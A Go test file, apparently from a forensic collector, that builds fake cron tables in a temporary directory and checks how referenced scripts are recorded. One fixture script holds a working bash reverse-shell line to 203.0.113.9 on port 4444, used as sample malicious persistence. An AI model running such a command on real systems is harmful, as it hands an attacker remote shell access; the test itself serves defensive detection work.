package collector

import (
	"bufio"
	"bytes"
	"context"
	"encoding/json"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
)

func TestAlvosCron(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("o cron só existe no Linux")
	}
	raiz := t.TempDir()
	escrever := func(rel, conteudo string, modo os.FileMode) string {
		p := filepath.Join(raiz, rel)
		os.MkdirAll(filepath.Dir(p), 0o755)
		if err := os.WriteFile(p, []byte(conteudo), modo); err != nil {
			t.Fatal(err)
		}
		return p
	}
	script := escrever("opt/atualiza.sh", "#!/bin/sh\nbash -i >& /dev/tcp/203.0.113.9/4444 0>&1\n", 0o755)
	binario := escrever("opt/job", "\x7fELF\x00\x00\x01", 0o755)
	grande := escrever("opt/grande.sh", strings.Repeat("echo ok\n", limiteConteudoCron/8+10), 0o755)
	ausente := filepath.Join(raiz, "opt/sumiu.sh")
	escrever("etc/cron.d/lab", "MAILTO=root\n# comentário\n"+
		"*/5 * * * * root "+script+" >/dev/null 2>&1\n"+
		"0 3 * * * root flock -n /tmp/x.lock "+binario+"\n"+
		"0 4 * * * root bash "+grande+"; "+ausente+"\n"+
		"0 5 * * * root find /tmp -delete\n", 0o644)
	escrever("etc/cron.d/outro", "@reboot root "+script+"\n", 0o644)
	// Script de /etc/cron.daily não é tabela de agendamento: não é lido aqui.
	escrever("etc/cron.daily/x", "#!/bin/sh\n/opt/nao-entra\n", 0o755)

	var saida bytes.Buffer
	f := alvosCron([]string{filepath.Join(raiz, "etc/cron.d/*"), filepath.Join(raiz, "etc/cron.daily/*")})
	if err := f(context.Background(), Env{MaxFileSize: 1 << 30}, &saida); err != nil {
		t.Fatal(err)
	}
	alvos := map[string]AlvoCron{}
	sc := bufio.NewScanner(&saida)
	sc.Buffer(nil, 4<<20)
	for sc.Scan() {
		var a AlvoCron
		if err := json.Unmarshal(sc.Bytes(), &a); err != nil {
			t.Fatalf("linha inválida: %v", err)
		}
		alvos[a.Caminho] = a
	}
	if len(alvos) != 4 {
		t.Fatalf("esperava 4 alvos, veio %d: %v", len(alvos), alvos)
	}
	if a := alvos[script]; a.Estado != "arquivo" || !a.Texto || !strings.Contains(a.Conteudo, "/dev/tcp/") || len(a.SHA256) != 64 || len(a.CitadoEm) != 2 {
		t.Errorf("script: %+v", a)
	}
	if a := alvos[binario]; a.Estado != "arquivo" || a.Texto || a.Conteudo != "" || len(a.SHA256) != 64 {
		t.Errorf("binário: %+v", a)
	}
	if a := alvos[grande]; a.Conteudo != "" || !a.Texto || a.Observacao == "" || len(a.SHA256) != 64 {
		t.Errorf("arquivo grande: estado %s, texto %v, obs %q", a.Estado, a.Texto, a.Observacao)
	}
	if a := alvos[ausente]; a.Estado != "ausente" {
		t.Errorf("ausente: %+v", a)
	}
}

func TestResolverCasa(t *testing.T) {
	if got := resolverCasa("~/bin/x", "/home/ana"); got != filepath.Join("/home/ana", "bin/x") {
		t.Error(got)
	}
	if got := resolverCasa("$HOME/x", ""); got != "" {
		t.Error(got)
	}
	if got := resolverCasa("/opt/x", ""); got != "/opt/x" {
		t.Error(got)
	}
}
